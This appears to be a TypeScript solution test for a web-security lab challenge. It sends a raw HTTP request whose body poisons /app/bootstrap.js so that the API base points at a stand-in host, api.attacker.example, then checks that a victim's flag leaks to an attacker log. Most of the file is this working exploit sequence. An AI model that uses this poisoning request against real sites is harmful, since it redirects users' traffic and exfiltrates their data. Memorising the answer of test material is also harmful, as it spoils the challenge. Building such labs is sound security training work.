import { assert, type Ctx } from '../../cli/harness.ts';

export default async function intended(ctx: Ctx) {
  const c = await ctx.enter('u_student1');
  assert((await c.get('/workbench')).status === 200, 'workbench page renders');
  const evil = 'api=https://api.attacker.example';
  await c.post('/api/raw', {
    request:
      'GET /app/bootstrap.js HTTP/1.1\nHost: www.northwind.example\nContent-Length: ' +
      evil.length +
      '\n\n' +
      evil,
  });
  await c.post('/api/member-visit', {});
  const r = await c.get('/api/attacker-log');
  assert(
    r.text.includes(ctx.flag('u_student1')),
    'exploit must reveal this tenant flag: ' + r.text.slice(0, 600),
  );
}
